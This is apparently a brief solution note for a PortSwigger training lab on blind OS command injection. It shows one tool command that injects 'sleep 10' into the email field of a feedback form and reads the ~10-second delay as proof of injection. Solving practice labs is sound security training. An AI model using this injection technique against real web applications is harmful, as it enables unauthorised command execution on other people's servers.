# Blind OS command injection with time delays

https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays

## Exploit

1. `python -m lib.cmdi.timing <lab-url> --path /feedback/submit --param email --base x --cmd 'sleep 10' --body 'csrf=<csrf>&name=x&email=x&subject=x&message=x'`
2. The separator whose request takes ~10s confirms the blind injection.
